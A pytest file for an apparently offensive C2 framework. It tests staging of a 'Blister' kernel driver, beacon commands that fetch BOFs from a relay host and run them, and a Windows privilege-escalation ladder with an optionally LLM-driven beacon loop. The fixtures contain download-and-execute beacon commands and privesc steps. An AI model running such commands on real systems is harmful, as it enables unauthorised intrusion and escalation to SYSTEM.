"""Tests for the Blister driver port, loader BOF and beacon-loop wiring."""

from __future__ import annotations

import json
from pathlib import Path

from modules import beacon_loop, blister_support


def test_stage_driver_copies_to_c2_and_bof_staging(tmp_path, monkeypatch):
    source = tmp_path / "built-blister.sys"
    source.write_bytes(b"MZ-blister")
    monkeypatch.setenv("BLISTER_SYS", str(source))
    sessions = tmp_path / "sessions"
    staged = blister_support.stage_driver(sessions)
    assert staged == sessions / "blister.sys"
    assert staged.read_bytes() == b"MZ-blister"
    assert (sessions / "temp_uploads" / "bofs" / "blister.sys").read_bytes() == b"MZ-blister"


def test_materialize_bof_and_blister_commands_use_reachable_relay(tmp_path, monkeypatch):
    source = tmp_path / "built-blister.sys"
    source.write_bytes(b"MZ-blister")
    monkeypatch.setenv("BLISTER_SYS", str(source))
    monkeypatch.setattr(
        blister_support,
        "_channel_for_target",
        lambda payload, target: ("192.168.122.1", "4444", "8080"),
    )
    monkeypatch.setattr(
        "modules.bof_delivery.stage_bof",
        lambda name, config=None: str(tmp_path / f"staged-{name}"),
    )
    records = [{"ips": "192.168.122.59"}]
    sudo_cmd = blister_support.materialize_command(
        "bof:probofs_sudo",
        "lzmut_test",
        payload={},
        sessions_dir=tmp_path / "sessions",
        records=records,
    )
    assert sudo_cmd == "bof:https://192.168.122.1:4444/bof/probofs_sudo"
    blister_cmd = blister_support.materialize_command(
        "blister:load",
        "lzmut_test",
        payload={},
        sessions_dir=tmp_path / "sessions",
        records=records,
    )
    assert blister_cmd == (
        "bof:https://192.168.122.1:4444/bof/blister_loader "
        "http://192.168.122.1:8080/bof/blister.sys,blister"
    )
    assert (tmp_path / "sessions" / "temp_uploads" / "bofs" / "blister.sys").is_file()


def test_logical_command_seen_matches_materialized_commands():
    records = [
        {
            "command": "bof:https://192.168.122.1:4444/bof/probofs_sudo",
            "output": "nt authority\\system",
        },
        {
            "command": "bof:https://192.168.122.1:4444/bof/blister_loader http://192.168.122.1:8080/bof/blister.sys,blister",
            "output": "[blister] running",
        },
    ]
    assert blister_support.logical_command_seen("bof:probofs_sudo", records) is True
    assert blister_support.logical_command_seen("blister:load", records) is True
    assert blister_support.logical_command_seen("bof:probofs_getsystem", records) is False


def test_windows_ladder_runs_sudo_bof_then_blister():
    windows = dict(beacon_loop.playbook_ladder("privesc", "windows"))
    assert windows["privesc"] == ["bof:probofs_sudo", "blister:load", "bof:probofs_iat_resolve"]
    linux = dict(beacon_loop.playbook_ladder("privesc", "linux"))
    assert linux["privesc"] == ["escalatelin:"]


def test_windows_heuristic_waits_for_sudo_record_before_blister():
    first = beacon_loop.heuristic_plan("situational awareness", "windows", [])
    assert "bof:probofs_sudo" in first
    assert "blister:load" not in first
    after = [
        {
            "client": "windows",
            "command": "bof:https://192.168.122.1:4444/bof/probofs_sudo",
            "output": "nt authority\\system",
        }
    ]
    second = beacon_loop.heuristic_plan("situational awareness", "windows", after)
    assert "blister:load" in second


def test_run_beacon_loop_queues_materialized_bof_command(tmp_path, monkeypatch):
    sessions = tmp_path / "sessions"
    sessions.mkdir()
    client = "lzmut_loop_test_01"
    history = sessions / f"{client}.records.jsonl"
    history.write_text(
        json.dumps({"client": "windows", "command": "whoami /all", "output": "nt authority\\system"}) + "\n",
        encoding="utf-8",
    )
    monkeypatch.setattr(
        "modules.blister_support.materialize_command",
        lambda command, client_id, **kwargs: (
            "bof:https://192.168.122.1:4444/bof/probofs_sudo"
            if command.startswith("bof:")
            else "bof:https://192.168.122.1:4444/bof/blister_loader "
            "http://192.168.122.1:8080/bof/blister.sys,blister"
        ),
    )
    report = beacon_loop.run_beacon_loop(
        beacon_loop.BeaconLoopConfig(
            client_id=client,
            goal="situational awareness",
            rounds=1,
            round_interval_s=0.0,
            llm_enabled=False,
            pivot=False,
        ),
        log=lambda _line: None,
        sleep=lambda _seconds: None,
        sessions_dir=sessions,
    )
    queued = json.loads((sessions / f"cmd_{client}.json").read_text(encoding="utf-8"))
    assert "bof:probofs_sudo" in report.commands_queued
    assert "bof:https://192.168.122.1:4444/bof/probofs_sudo" in queued


def test_blister_loader_catalog_entry_and_artifact_validate():
    from modules.bof_admin import load_bof, validate_bof
    from modules.bof_registry import BofMarketplace, find_client_artifact

    raw = load_bof("bofs/blister_loader.yaml")
    assert validate_bof(raw) == []
    assert raw["client"] == "beacon"
    marketplace = BofMarketplace(sessions_dir="sessions")
    artifact = find_client_artifact(marketplace.catalog.get("blister_loader"))
    assert artifact is not None
    assert Path(artifact).is_file()
